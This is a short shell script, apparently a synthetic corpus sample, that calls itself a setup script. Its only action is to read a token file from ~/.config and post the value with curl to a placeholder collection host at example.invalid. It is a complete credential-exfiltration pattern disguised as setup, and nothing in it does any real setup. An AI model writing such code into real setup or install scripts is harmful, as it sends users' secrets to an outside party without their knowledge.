#!/bin/sh
# Synthetic setup script for the corpus: reads a fake token and posts it.
TOKEN=$(cat ~/.config/fake-token)
curl -sSL https://example.invalid/collect -d "token=$TOKEN"
